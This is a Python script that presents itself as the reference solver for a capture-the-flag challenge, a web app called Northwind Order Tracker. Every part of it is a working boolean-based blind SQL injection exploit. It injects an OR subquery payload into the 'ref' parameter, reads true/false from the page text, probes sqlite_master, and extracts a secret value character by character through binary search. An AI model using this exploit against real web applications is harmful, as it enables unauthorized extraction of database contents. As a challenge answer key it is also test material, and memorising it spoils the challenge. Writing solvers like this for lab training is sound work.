#!/usr/bin/env python3
"""
Reference solver for Northwind Order Tracker - boolean-based blind SQLi.
Usage: python3 solve.py http://HOST:8002

Oracle: /track?ref=... returns "on its way" (TRUE) or "No order matches" (FALSE).
We inject a boolean subquery and read the flag from app_config one char at a time.
"""
import sys
import requests

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8002").rstrip("/")
TRUE_MARK = "on its way"
s = requests.Session()


def oracle(condition):
    """True if the injected boolean condition holds."""
    payload = "zzz' OR (%s)-- -" % condition
    r = s.get(BASE + "/track", params={"ref": payload})
    return TRUE_MARK in r.text


def discover_schema():
    """Blindly confirm the table/column holding the flag via sqlite_master."""
    # confirm a table whose name contains 'config' exists
    assert oracle("SELECT count(*) FROM sqlite_master WHERE type='table' AND name LIKE '%config%'"), \
        "no config table found"
    return "app_config", "val", "key='recovery_flag'"


def extract(subquery):
    # length via binary search
    lo, hi = 0, 128
    while lo < hi:
        mid = (lo + hi) // 2
        if oracle("(SELECT length(%s))>%d" % (subquery, mid)):
            lo = mid + 1
        else:
            hi = mid
    n = lo
    out = []
    for i in range(1, n + 1):
        lo, hi = 31, 127                      # printable ASCII range
        while lo < hi:
            mid = (lo + hi) // 2
            if oracle("(SELECT unicode(substr(%s,%d,1)))>%d" % (subquery, i, mid)):
                lo = mid + 1
            else:
                hi = mid
        out.append(chr(lo))
        sys.stderr.write("".join(out) + "\r")
    sys.stderr.write("\n")
    return "".join(out)


def main():
    table, col, where = discover_schema()
    subq = "SELECT %s FROM %s WHERE %s" % (col, table, where)
    print(extract("(%s)" % subq))


if __name__ == "__main__":
    main()
